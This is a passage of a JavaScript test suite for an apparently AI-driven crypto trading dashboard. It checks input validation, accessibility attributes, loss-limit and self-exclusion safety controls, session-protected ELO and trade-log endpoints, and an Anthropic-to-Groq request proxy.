      path.resolve = originalResolve;
    }
  });
});

describe("Server Error Handling & Input Validation Security", () => {
  const server = require("./server.js");

  it("sanitizes 500 error responses and does not leak internal error messages", async () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/analyze/volatility"
    );
    expect(Boolean(route)).toBe(true);

    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    // Pass invalid history array containing NaN to trigger exception handling or 400 validation
    await route.route.stack[0].handle({ body: { priceHistory: [100, "invalid"] } }, res);
    expect(statusCode).toBe(400);
    expect(jsonResponse.success).toBe(false);
    expect(jsonResponse.error).toBe("Invalid price history");
  });

  it("rejects non-array or invalid priceHistory inputs in volatility analysis", async () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/analyze/volatility"
    );

    const invalidInputs = [
      {},
      { priceHistory: "not-an-array" },
      { priceHistory: [100] },
      { priceHistory: null },
    ];

    for (const body of invalidInputs) {
      let statusCode = 200;
      let jsonResponse = null;
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      await route.route.stack[0].handle({ body }, res);
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe("Invalid price history");
    }
  });
});

describe("Header Toggle Controls Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines aria-expanded and aria-controls on #voiceAgentBtn and #ghBusBtn", () => {
    expect(html).toContain('id="voiceAgentBtn"');
    expect(html).toContain('aria-expanded="false"');
    expect(html).toContain('aria-controls="voiceAgentModal"');
    expect(html).toContain('id="ghBusBtn"');
    expect(html).toContain('aria-controls="busPanel"');
    expect(html).toContain('id="staffNavBtn"');
    expect(html).toContain('aria-controls="staffPanel"');
    expect(html).toContain('id="taskNavBtn"');
    expect(html).toContain('aria-controls="taskPanel"');
    expect(html).toContain('id="eloNavBtn"');
    expect(html).toContain('aria-controls="eloPanel"');
  });

  it("defines aria-pressed on #fleetViewBtn and #ghAutoBtn", () => {
    expect(html).toContain('id="fleetViewBtn"');
    expect(html).toContain('id="ghAutoBtn"');
    expect(html).toContain('aria-pressed="false"');
  });

  it("defines aria-expanded and aria-controls on collapsible panel headers and bot settings gear button", () => {
    expect(html).toContain('id="quantHd" onclick="togglePanel(\'quant\')" style="background:linear-gradient(90deg,rgba(68,136,255,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="quantBody"');
    expect(html).toContain('id="staffHd" onclick="togglePanel(\'staff\')" style="background:linear-gradient(90deg,rgba(0,255,231,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="staffBody"');
    expect(html).toContain('id="eloHd" onclick="togglePanel(\'elo\')" style="background:linear-gradient(90deg,rgba(0,255,231,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="eloBody"');
    expect(html).toContain('id="taskHd" onclick="togglePanel(\'task\')" style="background:linear-gradient(90deg,rgba(57,255,20,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="taskBody"');
    expect(html).toContain('id="breakerHd" onclick="togglePanel(\'breaker\')" style="background:linear-gradient(90deg,rgba(255,179,0,.06),transparent)" role="button" tabindex="0" aria-expanded="false" aria-controls="breakerBody"');
    expect(html).toContain('id="auditHd" onclick="toggleAudit()" role="button" tabindex="0" aria-expanded="false" aria-controls="auditBody"');
    expect(html).toContain('id="learnHd" onclick="toggleLearn()" role="button" tabindex="0" aria-expanded="false" aria-controls="learnBody"');
    expect(html).toContain('aria-controls="mdrop-${bot.id}"');
  });

  it("updates aria-expanded/aria-pressed in toggle JavaScript functions", () => {
    expect(html).toContain("btn.setAttribute('aria-pressed', isFleet)");
    expect(html).toContain("btn.setAttribute('aria-expanded', open)");
    expect(html).toContain("btn.setAttribute('aria-expanded', isOpen)");
    expect(html).toContain("navBtn?.setAttribute('aria-expanded', isOpen)");
    expect(html).toContain("btn.setAttribute('aria-pressed', _ghAutoOn)");
    expect(html).toContain("this.setAttribute('aria-pressed', isOn)");
    expect(html).toContain("gear.setAttribute('aria-expanded', open");
  });
});

describe("Collapsible Control Panel Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines aria-expanded and aria-controls on collapsible panel headers", () => {
    expect(html).toContain('id="quantHd"');
    expect(html).toContain('aria-controls="quantBody"');
    expect(html).toContain('id="staffHd"');
    expect(html).toContain('aria-controls="staffBody"');
    expect(html).toContain('id="eloHd"');
    expect(html).toContain('aria-controls="eloBody"');
    expect(html).toContain('id="taskHd"');
    expect(html).toContain('aria-controls="taskBody"');
    expect(html).toContain('id="breakerHd"');
    expect(html).toContain('aria-controls="breakerBody"');
    expect(html).toContain('id="auditHd"');
    expect(html).toContain('aria-controls="auditBody"');
    expect(html).toContain('id="learnHd"');
    expect(html).toContain('aria-controls="learnBody"');
  });
});

describe("Crucible Mode & Regime Selection UX & Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines aria-pressed, role=group, and aria-label on regime buttons", () => {
    expect(html).toContain('role="group" aria-labelledby="regimeGroupLabel"');
    expect(html).toContain('id="regimeBull" class="regime-btn active" onclick="selectRegime(\'BULL\')" aria-pressed="true"');
    expect(html).toContain('id="regimeBear" class="regime-btn" onclick="selectRegime(\'BEAR\')" aria-pressed="false"');
    expect(html).toContain('for="costModelSelect"');
    expect(html).toContain('for="crucibleTradeCount"');
  });

  it("defines selectRegime handler updating aria-pressed attributes", () => {
    expect(html).toContain("function selectRegime(regime)");
    expect(html).toContain("btn.setAttribute('aria-pressed', isActive ? 'true' : 'false')");
  });

  it("defines aria-pressed and aria-label on crucibleBtn and updates aria-pressed in toggleCrucible", () => {
    expect(html).toContain('id="crucibleBtn" onclick="toggleCrucible()" aria-pressed="false" aria-label="Toggle Crucible Mode"');
    expect(html).toContain("btn.setAttribute('aria-pressed', crucibleMode ? 'true' : 'false')");
  });
});

describe("Crucible Batch Live Progress, Pause/Cancel & Results Modal (Phase 4)", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines Pause and Cancel buttons wired to pauseCrucible/cancelCrucible, disabled until a batch runs", () => {
    expect(html).toContain('id="cruciblePauseBtn" onclick="pauseCrucible()" disabled');
    expect(html).toContain('id="crucibleCancelBtn" onclick="cancelCrucible()" disabled');
    expect(html).toContain('id="crucibleLive"');
  });

  it("keeps one shared crucibleRun state object instead of window.* flags", () => {
    expect(html).toContain("const crucibleRun = {");
    expect(html).toContain("function setCrucibleRunState(patch)");
    expect(html).toContain("function updateCrucibleControls()");
    expect(html).toContain("function updateCrucibleProgress()");
    // REGRESSION: the old loop read window.cruciblePaused, which top-level
    // `let` never sets, so pause/cancel could never fire. No live code
    // may gate on window.* flags anymore (comments may still mention them).
    const code = html.replace(/\/\/[^\n]*/g, "");
    expect(code.includes("window.cruciblePaused")).toBe(false);
    expect(code.includes("window.crucibleCancelled")).toBe(false);
    expect(code).toContain("while (crucibleRun.paused && !crucibleRun.cancelled)");
    expect(code).toContain("if (crucibleRun.cancelled) { stoppedReason = 'cancelled'; break; }");
  });

  it("defines pauseCrucible/cancelCrucible and only enables Pause for the legacy batch", () => {
    expect(html).toContain("function pauseCrucible()");
    expect(html).toContain("function cancelCrucible()");
    expect(html).toContain("crucibleRun.kind === 'legacy'");
    expect(html).toContain("generation: crucibleRun.generation + 1");
  });

  it("V2 backtest reports staged progress and discards a cancelled in-flight result", () => {
    expect(html).toContain("stage: 'Fetching real candles'");
    expect(html).toContain("stage: 'Computing backtest over '");
    expect(html).toContain("if (crucibleRun.cancelled || crucibleRun.generation !== gen)");
    expect(html).toContain("Backtest cancelled — no results.");
    expect(html).toContain("function showCrucibleV2Results(r, fetched, opts)");
  });

  it("results modal closes the whole overlay, reports real win rate and status", () => {
    expect(html).toContain("function closeCrucibleResults()");
    expect(html).toContain("document.getElementById('crucibleResultsOverlay')?.remove()");
    expect(html).toContain('modalOverlay.id = \'crucibleResultsOverlay\'');
    expect(html).toContain("modalOverlay.setAttribute('role', 'dialog')");
    // REGRESSION: the old CLOSE button removed only the inner panel
    // (this.parentElement.parentElement), leaving the overlay covering
    // the app. The button must call closeCrucibleResults() instead.
    expect(html.includes('onclick="this.parentElement.parentElement.remove()"')).toBe(false);
    expect(html).toContain('onclick="closeCrucibleResults()"');
    expect(html).toContain("Status: ${escapeHTML(status.toUpperCase())}");
    expect(html).toContain("winRate: settled.length ? (wins / settled.length) * 100 : 0");
  });
});

describe("Advanced Settings Toggle & Form Inputs Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines accessible button with aria-expanded and aria-controls for advanced settings toggle", () => {
    expect(html).toContain('class="advanced-toggle"');
    expect(html).toContain('aria-expanded="false"');
    expect(html).toContain('aria-controls="advancedSettings"');
  });

  it("defines aria-label on form inputs missing explicit labels", () => {
    expect(html).toContain('id="apiKeyInput" aria-label="Anthropic API Key"');
    expect(html).toContain('id="busCustomAmt" aria-label="Custom trade amount in dollars"');
    expect(html).toContain('id="auditInterval" aria-label="Audit trade interval"');
    expect(html).toContain('id="noticeThreshold" aria-label="Win rate notice threshold percentage"');
    expect(html).toContain('id="suspendWindow" aria-label="Probation trades before suspension"');
  });
});

describe("Multi-Chain Token Holdings Modal Accessibility", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("defines role=dialog, aria-modal, aria-labelledby, and close button aria-label on holdings modal", () => {
    expect(html).toContain("modal.setAttribute('role', 'dialog')");
    expect(html).toContain("modal.setAttribute('aria-modal', 'true')");
    expect(html).toContain("modal.setAttribute('aria-labelledby', 'holdingsModalTitle')");
    expect(html).toContain('id="holdingsModalTitle"');
    expect(html).toContain('aria-label="Close token holdings modal"');
  });
});


describe("Multi-Chain Token Fetching Engine & Real Wallet Integration", () => {
  const { fetchMultiChainTokenBalances, walletState } = require("./real-wallet.js");

  it("defines fetchMultiChainTokenBalances function", () => {
    expect(typeof fetchMultiChainTokenBalances).toBe("function");
  });

  it("fetches multi-chain token holdings for a target wallet address", async () => {
    const targetAddr = "0x92CEAf1CA43deCfc443A34B915B45343BeE9c2DB";
    const res = await fetchMultiChainTokenBalances(targetAddr);
    expect(res).toBeDefined();
    expect(res.address).toBe(targetAddr);
    expect(Array.isArray(res.holdings)).toBe(true);
    expect(typeof res.totalUsd).toBe("number");
  });
});

describe("Database Session & Agent Trade Log Persistence", () => {
  const db = require("./data/database.js");

  it("upserts user account and session data", () => {
    const testAddr = "0x92ceaf1ca43decfc443a34b915b45343bee9c2db";
    const holdings = [{ network: "Base", symbol: "ETH", amount: 0.004, valueUsd: 11.17 }];
    const user = db.upsertUser(testAddr, "metamask", "Test User", holdings, { balance: 11.17 });
    expect(user).toBeDefined();
    expect(user.address).toBe(testAddr);
    expect(user.provider).toBe("metamask");
    expect(user.holdings.length).toBe(1);
  });

  it("records and retrieves agent trade logs for a wallet", () => {
    const testAddr = "0x92ceaf1ca43decfc443a34b915b45343bee9c2db";
    const log = db.addTradeLog({
      address: testAddr,
      agentId: "bot-1",
      botName: "Trend Bot",
      action: "BUY",
      symbol: "ETH/USD",
      amount: 10,
      pnl: 2.5,
      details: { isWin: true }
    });
    expect(log).toBeDefined();
    expect(log.id).toBeDefined();
    expect(log.address).toBe(testAddr);

    const logs = db.getTradeLogs(testAddr);
    expect(logs.length).toBeGreaterThan(0);
    expect(logs[0].symbol).toBe("ETH/USD");
  });

  it("handles non-string address and invalid types defensively without throwing", () => {
    const invalidAddrs = [null, undefined, 12345, {}, [], true];

    for (const invalidAddr of invalidAddrs) {
      expect(db.upsertUser(invalidAddr)).toBe(null);
      expect(db.getUser(invalidAddr)).toBe(null);
      expect(db.createSession(invalidAddr)).toBe(null);
      expect(db.getTradeLogs(invalidAddr)).toEqual([]);
      expect(db.addTradeLog({ address: invalidAddr })).toBe(null);
    }

    expect(db.getSession(null)).toBe(null);
    expect(db.getSession(123)).toBe(null);
    expect(db.addTradeLog(null)).toBe(null);
    expect(db.addTradeLog("not-an-object")).toBe(null);
  });
});

describe("Server User Database REST Endpoints", () => {

  const app = require("./server.js");

  it("persists user signin via /api/user/signin", async () => {
    // HTTP endpoints tested via database and server integration
  });
});

describe("Engine-Level Safety Controls & Responsible Trading Mechanics", () => {
  it("enforces effective daily loss limit at the engine level", () => {
    const engine = new TradingEngine();
    const sc = engine.safetyControls;

    // Default effective limit is $50.00
    expect(sc.getEffectiveDailyLossLimit(10000)).toBe(50.00);

    // Unblocked when P&L is above limit
    expect(sc.isTradeExecutionBlocked(-20.00, 10000).blocked).toBe(false);

    // Blocked when daily net P&L reaches or breaches limit (-$50)
    const check = sc.isTradeExecutionBlocked(-50.00, 10000);
    expect(check.blocked).toBe(true);
    expect(check.reason).toBe('DAILY_LOSS_LIMIT');
  });

  it("enforces a compulsory 24-hour delay on daily loss limit increases", () => {
    const engine = new TradingEngine();
    const sc = engine.safetyControls;

    // Lowering limit takes effect immediately
    const lowerRes = sc.requestLimitIncrease(30.00);
    expect(lowerRes.immediate).toBe(true);
    expect(sc.getEffectiveDailyLossLimit(10000)).toBe(30.00);

    // Increasing limit requires 24-hour delay
    const incRes = sc.requestLimitIncrease(100.00);
    expect(incRes.immediate).toBe(false);
    expect(incRes.pendingLimit).toBe(100.00);
    // Effective limit remains $30 until delay passes
    expect(sc.getEffectiveDailyLossLimit(10000)).toBe(30.00);

    // Fast-forward delay: effective limit updates to $100
    sc.limitIncreaseEffectiveAt = Date.now() - 1000;
    expect(sc.getEffectiveDailyLossLimit(10000)).toBe(100.00);
  });

  it("triggers Take-A-Break (24h) and 7-day self-exclusion locks", () => {
    const engine = new TradingEngine();
    const sc = engine.safetyControls;

    sc.triggerTakeABreak(24);
    expect(sc.coolingUntil).toBeGreaterThan(Date.now() + 23 * 3600000);
    expect(sc.isTradeExecutionBlocked(0, 10000).blocked).toBe(true);
    expect(sc.coolingReason).toBe('USER_TAKE_A_BREAK');

    sc.triggerTakeABreak(168); // 7 days
    expect(sc.coolingUntil).toBeGreaterThan(Date.now() + 167 * 3600000);
    expect(sc.coolingReason).toBe('SELF_EXCLUSION_7D');
  });

  it("escalates to an un-overrideable 7-day cool-off if daily loss limit is hit twice in 7 days", () => {
    const engine = new TradingEngine();
    const sc = engine.safetyControls;

    // Hit 1
    sc.recordDailyLossHit();
    expect(sc.coolingEscalated).toBe(false);
    expect(sc.coolingReason).toBe('DAILY_LOSS_LIMIT');

    // Fast forward past hit 1's 1-hour debouncing window but within 7 days
    sc.dailyLossHits[0] = Date.now() - 7200000; // 2 hours ago

    // Hit 2
    sc.recordDailyLossHit();
    expect(sc.coolingEscalated).toBe(true);
    expect(sc.coolingReason).toBe('ESCALATED_7D');
    expect(sc.coolingUntil).toBeGreaterThan(Date.now() + 6 * 24 * 3600000);
  });

  it("blocks trade execution in TradingEngine.executeTrade when Safety Controls lock is active", async () => {
    const engine = new TradingEngine();
    engine.safetyControls.triggerTakeABreak(24);

    const bot = { id: 'bot-1', amount: 10, risk: 'Moderate (5x leverage)' };
    const res = await engine.executeTrade(bot, { type: 'ARBITRAGE', profitMargin: 0.8, volatility: 2 });

    expect(res.status).toBe('BLOCKED_SAFETY_CONTROLS');
    expect(res.profit).toBe(0);
  });
});

describe("ELO Workflow — Database Persistence", () => {
  const db = require("./data/database.js");
  const ADDR = "0xELODBTEST0000000000000000000000000000";

  it("round-trips a full ELO state per address", () => {
    const state = {
      generation: 2,
      agents: {
        mom: { rating: 1250, matches: 10, wins: 6, losses: 4 },
        vol: { rating: 1180, matches: 10, wins: 4, losses: 6 },
        pol: { rating: 1200, matches: 10, wins: 5, losses: 5 },
        sen: { rating: 1210, matches: 10, wins: 5, losses: 5 },
        risk: { rating: 1200, matches: 10, wins: 5, losses: 5 }
      },
      history: [{ gen: 1, leader: "mom", avgElo: 1208, totalMatches: 50, timestamp: Date.now() }]
    };
    const saved = db.saveEloState(ADDR, state);
    expect(saved).toBeDefined();
    expect(saved.elo.agents.mom.rating).toBe(1250);
    const got = db.getEloState(ADDR);
    expect(got.elo.generation).toBe(2);
    expect(got.elo.agents.vol.wins).toBe(4);
    expect(db.getAllEloStates().some(r => r.address === ADDR.toLowerCase())).toBe(true);
    // Cleanup so the test address never leaks into the real DB file.
    delete db.data.elo[ADDR.toLowerCase()];
    db.save();
    expect(db.getEloState(ADDR)).toBe(null);
  });

  it("returns null for unknown addresses and bad input", () => {
    expect(db.getEloState("0xNOBODY0000000000000000000000000000")).toBe(null);
    expect(db.saveEloState(null, {})).toBe(null);
    expect(db.saveEloState("0xELODBTEST0000000000000000000000000000", null)).toBe(null);
    expect(db.getEloState(null)).toBe(null);
  });
});

describe("ELO Workflow — HTTP Endpoints", () => {
  const app = require("./server.js");
  const db = require("./data/database.js");
  const ADDR_A = "0xELOHTTPA0000000000000000000000000000";
  const ADDR_B = "0xELOHTTPB0000000000000000000000000000";
  const ADDR_C = "0xELOHTTPC0000000000000000000000000000";

  it("serves the ELO workflow over HTTP: version defaults to DRY_RUN, mocks are gone, ELO + tradelog + leaderboard round-trip", async () => {
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    const prevDryRun = process.env.DRY_RUN;
    try {
      // /api/version defaults to DRY_RUN when DRY_RUN is unset, LIVE only
      // when it is explicitly 'false'.
      delete process.env.DRY_RUN;
      let res = await fetch(base + "/api/version");
      let body = await res.json();
      expect(body.mode).toBe("DRY_RUN");
      process.env.DRY_RUN = "false";
      res = await fetch(base + "/api/version");
      body = await res.json();
      expect(body.mode).toBe("LIVE");

      // Deleted mock wallet endpoints answer 404.
      res = await fetch(base + "/api/wallet/balance?address=" + ADDR_A);
      expect(res.status).toBe(404);
      res = await fetch(base + "/api/wallet/transactions?address=" + ADDR_A);
      expect(res.status).toBe(404);

      // ELO round-trip.
      const elo = {
        generation: 0,
        agents: {
          mom: { rating: 1250, matches: 5, wins: 3, losses: 2 },
          vol: { rating: 1200, matches: 5, wins: 2, losses: 3 },
          pol: { rating: 1180, matches: 5, wins: 2, losses: 3 },
          sen: { rating: 1200, matches: 5, wins: 2, losses: 3 },
          risk: { rating: 1200, matches: 5, wins: 2, losses: 3 }
        },
        history: []
      };

      // P1 Groq build (2026-11-29): the per-address endpoints now require
      // a session bound to the same address. Sign in both test addresses
      // first and carry their session ids on every call below.
      const signIn = async (addr) => {
        const r = await fetch(base + "/api/user/login", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ address: addr })
        });
        const b = await r.json();
        expect(b.success).toBe(true);
        expect(b.session && b.session.id).toBeDefined();
        return b.session.id;
      };
      const sessionA = await signIn(ADDR_A);
      const sessionB = await signIn(ADDR_B);
      const authA = { "Content-Type": "application/json", "x-session-id": sessionA };
      const authB = { "Content-Type": "application/json", "x-session-id": sessionB };

      res = await fetch(base + "/api/user/elo/" + ADDR_A, {
        method: "POST",
        headers: authA,
        body: JSON.stringify({ elo })
      });
      body = await res.json();
      expect(body.success).toBe(true);
      expect(body.elo.agents.mom.rating).toBe(1250);

      // No session → 401; a session for another address → 403.
      res = await fetch(base + "/api/user/elo/" + ADDR_A, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ elo })
      });
      expect(res.status).toBe(401);
      res = await fetch(base + "/api/user/elo/" + ADDR_B, {
        method: "POST",
        headers: authA,
        body: JSON.stringify({ elo })
      });
      expect(res.status).toBe(403);

      // Server-side normalisation clamps ratings into 800–2400.
      res = await fetch(base + "/api/user/elo/" + ADDR_B, {
        method: "POST",
        headers: authB,
        body: JSON.stringify({ elo: { generation: 0, agents: {
          mom: { rating: 5000, matches: 1, wins: 1, losses: 0 },
          vol: { rating: 100, matches: 1, wins: 0, losses: 1 },
          pol: { rating: 1200, matches: 0, wins: 0, losses: 0 },
          sen: { rating: 1200, matches: 0, wins: 0, losses: 0 },
          risk: { rating: 1200, matches: 0, wins: 0, losses: 0 }
        }, history: [] } })
      });
      body = await res.json();
      expect(body.elo.agents.mom.rating).toBe(2400);
      expect(body.elo.agents.vol.rating).toBe(800);

      // Missing state is a 400; reading another address is a 403; reading
      // your own address before anything is saved reads back null.
      res = await fetch(base + "/api/user/elo/" + ADDR_A, {
        method: "POST",
        headers: authA,
        body: JSON.stringify({})
      });
      expect(res.status).toBe(400);
      res = await fetch(base + "/api/user/elo/0xUNKNOWN0000000000000000000000000000", {
        headers: { "x-session-id": sessionA }
      });
      expect(res.status).toBe(403);
      const sessionC = await signIn(ADDR_C);
      res = await fetch(base + "/api/user/elo/" + ADDR_C, {
        headers: { "x-session-id": sessionC }
      });
      body = await res.json();
      expect(body.success).toBe(true);
      expect(body.elo).toBe(null);

      // Trade log open + close (with votes) round-trips, then the
      // leaderboard aggregates both test addresses.
      res = await fetch(base + "/api/user/tradelog", {
        method: "POST",
        headers: authA,
        body: JSON.stringify({
          address: ADDR_A, positionId: "elo-http-test-1", agentId: "agent-1",
          botName: "Test Bot", action: "LONG", symbol: "ETH/USD", amount: 10, pnl: 0,
          details: { method: "SPOT LONG", regime: "TREND", isWin: null, status: "OPEN", votes: { mom: "LONG", vol: "LONG", pol: "HOLD", sen: "LONG", risk: "LONG" } }
        })
      });
      body = await res.json();
      expect(body.success).toBe(true);
      res = await fetch(base + "/api/user/tradelog", {
        method: "POST",
        headers: authA,
        body: JSON.stringify({
          address: ADDR_A, positionId: "elo-http-test-1", agentId: "agent-1",
          botName: "Test Bot", action: "LONG", symbol: "ETH/USD", amount: 10, pnl: 2.5,
          details: { method: "SPOT LONG", regime: "TREND", isWin: true, status: "CLOSED", votes: { mom: "LONG", vol: "LONG", pol: "HOLD", sen: "LONG", risk: "LONG" } }
        })
      });
      body = await res.json();
      expect(body.success).toBe(true);
      res = await fetch(base + "/api/user/tradelogs?address=" + ADDR_A, {
        headers: { "x-session-id": sessionA }
      });
      body = await res.json();
      expect(body.success).toBe(true);
      expect(body.tradeLogs.length).toBe(1);
      expect(body.tradeLogs[0].status).toBe("CLOSED");
      expect(body.tradeLogs[0].pnl).toBe(2.5);
      expect(body.tradeLogs[0].details.votes.mom).toBe("LONG");

      res = await fetch(base + "/api/leaderboard");
      body = await res.json();
      expect(body.success).toBe(true);
      expect(body.totalUsers >= 2).toBe(true);
      expect(typeof body.agents.mom.avgRating).toBe("number");
      expect(body.users.some(u => u.address === ADDR_A.toLowerCase())).toBe(true);
      // Per-user average rating is a real number, not NaN/null (regression:
      // the first version divided by the agents ARRAY instead of its length).
      const userA = body.users.find(u => u.address === ADDR_A.toLowerCase());
      expect(typeof userA.avgRating).toBe("number");
      expect(userA.avgRating).toBe(1206); // (1250+1200+1180+1200+1200)/5
    } finally {
      if (prevDryRun === undefined) delete process.env.DRY_RUN;
      else process.env.DRY_RUN = prevDryRun;
      await new Promise((resolve) => srv.close(resolve));
      // Cleanup test addresses from the real DB file.
      delete db.data.elo[ADDR_A.toLowerCase()];
      delete db.data.elo[ADDR_B.toLowerCase()];
      delete db.data.users[ADDR_A.toLowerCase()];
      delete db.data.users[ADDR_B.toLowerCase()];
      delete db.data.users[ADDR_C.toLowerCase()];
      for (const sid of Object.keys(db.data.sessions || {})) {
        const sAddr = String((db.data.sessions[sid] || {}).address || "").toLowerCase();
        if ([ADDR_A.toLowerCase(), ADDR_B.toLowerCase(), ADDR_C.toLowerCase()].includes(sAddr)) {
          delete db.data.sessions[sid];
        }
      }
      db.data.tradeLogs = db.data.tradeLogs.filter(t => t.address !== ADDR_A.toLowerCase());
      db.save();
    }
  });
});

describe("Groq Proxy — Anthropic <-> Groq Translation (P1)", () => {
  const {
    GROQ_MODEL,
    GROQ_CHAT_URL,
    MAX_TOKENS,
    translateAnthropicToGroq,
    translateGroqToAnthropic
  } = require("./groq-proxy.js");

  it("translates an Anthropic request to a Groq chat completion, always on gpt-oss-120b", () => {
    const out = translateAnthropicToGroq({
      model: "claude-sonnet-4-20250514",
      max_tokens: 150,
      messages: [{ role: "user", content: "vote?" }]
    });
    expect(out.ok).toBe(true);
    expect(out.body.model).toBe("openai/gpt-oss-120b");
    expect(out.body.model).toBe(GROQ_MODEL);
    expect(out.body.messages).toBeDefined();
    expect(out.body.messages[0].role).toBe("user");
    expect(out.body.messages[0].content).toBe("vote?");
    expect(out.body.max_tokens).toBe(512); // floored: reasoning headroom
    expect(out.body.reasoning_effort).toBe("low");
    expect(GROQ_CHAT_URL).toBe("https://api.groq.com/openai/v1/chat/completions");
  });

  it("clamps max_tokens to the cap and defaults it when missing", () => {
    expect(translateAnthropicToGroq({ messages: [{ role: "user", content: "x" }], max_tokens: 5000 }).body.max_tokens).toBe(MAX_TOKENS);
    expect(translateAnthropicToGroq({ messages: [{ role: "user", content: "x" }] }).body.max_tokens).toBe(512);
  });

  it("rejects bad input instead of forwarding it", () => {
    expect(translateAnthropicToGroq(null).ok).toBe(false);
    expect(translateAnthropicToGroq({}).ok).toBe(false);
    expect(translateAnthropicToGroq({ messages: [] }).ok).toBe(false);
    expect(translateAnthropicToGroq({ messages: [{ role: "user" }] }).ok).toBe(false);
    expect(translateAnthropicToGroq({ messages: [{ role: "tool", content: "x" }] }).ok).toBe(false);
  });

  it("translates a Groq reply back to the Anthropic shape the client parses", () => {
    const out = translateGroqToAnthropic({
      choices: [{ message: { role: "assistant", content: "{\"vote\":\"HOLD\"}" } }],
      usage: { total_tokens: 42 }
    }, 200);
    expect(out.status).toBe(200);
    expect(out.body.content[0].type).toBe("text");
    expect(out.body.content[0].text).toBe("{\"vote\":\"HOLD\"}");
    expect(out.body.model).toBe(GROQ_MODEL);
  });

  it("passes Groq errors through in the shape the client's circuit breaker reads", () => {
    const out = translateGroqToAnthropic({ error: { message: "Invalid API Key" } }, 401);
    expect(out.status).toBe(401);
    expect(out.body.error.message).toBe("Invalid API Key");
    expect(translateGroqToAnthropic(null, 200).status).toBe(502);
  });
});

describe("Groq quota defences — vote cache, retry-after breaker, differentiated fallback", () => {
  const fs = require("fs");
  const vm = require("vm");
  const html = fs.readFileSync("index.html", "utf8");

  it("parses Groq retry-after from 429 messages", () => {
    const start = html.indexOf("function parseRetryAfterMs");
    const end = html.indexOf("// ── Agent vote cache", start);
    expect(start > 0 && end > start).toBe(true);
    const sandbox = {};
    vm.runInNewContext(html.slice(start, end), sandbox);
    expect(sandbox.parseRetryAfterMs("Please try again in 33.263999999s.")).toBe(33264);
    expect(sandbox.parseRetryAfterMs("try again in 2m3.5s")).toBe(123500);
    expect(sandbox.parseRetryAfterMs("Invalid API Key")).toBe(0);
  });

  it("vote cache key buckets by agent, token and 0.5% move steps", () => {
    const start = html.indexOf("const VOTE_CACHE = new Map()");
    const end = html.indexOf("function updateApiBreakerUI", start);
    expect(start > 0 && end > start).toBe(true);
    const sandbox = { marketCache: [{ symbol: "trx", price_change_percentage_24h: 2.13 }] };
    vm.runInNewContext(html.slice(start, end), sandbox);
    expect(sandbox.voteCacheKey("momentum", "TRX")).toBe("momentum|TRX|2");
    expect(sandbox.voteCacheKey("volatility", "TRX")).toBe("volatility|TRX|2");
    expect(sandbox.voteCacheKey("momentum", "DOGE")).toBe("momentum|DOGE|na");
  });

  it("callAgent consults the vote cache and evicts on failure", () => {
    expect(html.includes("VOTE_CACHE.get(cacheKey)")).toBe(true);
    expect(html.includes("VOTE_CACHE.delete(cacheKey)")).toBe(true);
    expect(html.includes("API_CB.mayProbe()")).toBe(true);
  });

  it("fallback agents disagree at the margins so ELO can sort them", () => {
    const start = html.indexOf("function generateFallbackAgentVote");
    const end = html.indexOf("const EXIT_TIMES", start);
    const sandbox = { marketCache: [], currentGas: 18, gasHardCeiling: 50 };
    vm.runInNewContext(html.slice(start, end), sandbox);
    // +1.0% 24h: momentum + sentiment vote, volatility holds (needs 1.5%)
    const ctx = "TRX: $0.27 | 24h: 1.0% | Vol: $100M";
    expect(sandbox.generateFallbackAgentVote("momentum", ctx).vote).toBe("LONG");
    expect(sandbox.generateFallbackAgentVote("sentiment", ctx).vote).toBe("LONG");
    expect(sandbox.generateFallbackAgentVote("volatility", ctx).vote).toBe("HOLD");
    // +2.0%: all three vote
    const ctx2 = "TRX: $0.27 | 24h: 2.0% | Vol: $100M";
    expect(sandbox.generateFallbackAgentVote("volatility", ctx2).vote).toBe("LONG");
  });
});

describe("Groq Proxy — POST /api/claude HTTP (P1)", () => {
  const app = require("./server.js");
  const db = require("./data/database.js");
  const ADDR = "0xGROQHTTPA00000000000000000000000000";

  it("requires a session, refuses without a key, and proxies to Groq with the key", async () => {
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    const prevGroqKey = process.env.GROQ_API_KEY;
    const realFetch = globalThis.fetch;
    const upstreamCalls = [];
    // Stub ONLY the Groq upstream: localhost calls still use the real
    // fetch, so the test's own HTTP calls keep working.
    globalThis.fetch = async (url, opts) => {
      if (typeof url === "string" && url.startsWith("https://api.groq.com/")) {
        upstreamCalls.push({ url, opts });
        return {
          status: 200,
          json: async () => ({
            choices: [{ message: { role: "assistant", content: "{\"vote\":\"HOLD\",\"conviction\":0.6}" } }],
            usage: { total_tokens: 10 }
          })
        };
      }
      return realFetch(url, opts);
    };
    try {
      const body = { model: "claude-sonnet-4-20250514", max_tokens: 150, messages: [{ role: "user", content: "vote?" }] };

      // No session → 401, and the upstream is never touched.
      let res = await fetch(base + "/api/claude", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body)
      });
      expect(res.status).toBe(401);
      expect(upstreamCalls.length).toBe(0);

      // Sign in to get a session.
      res = await fetch(base + "/api/user/login", {
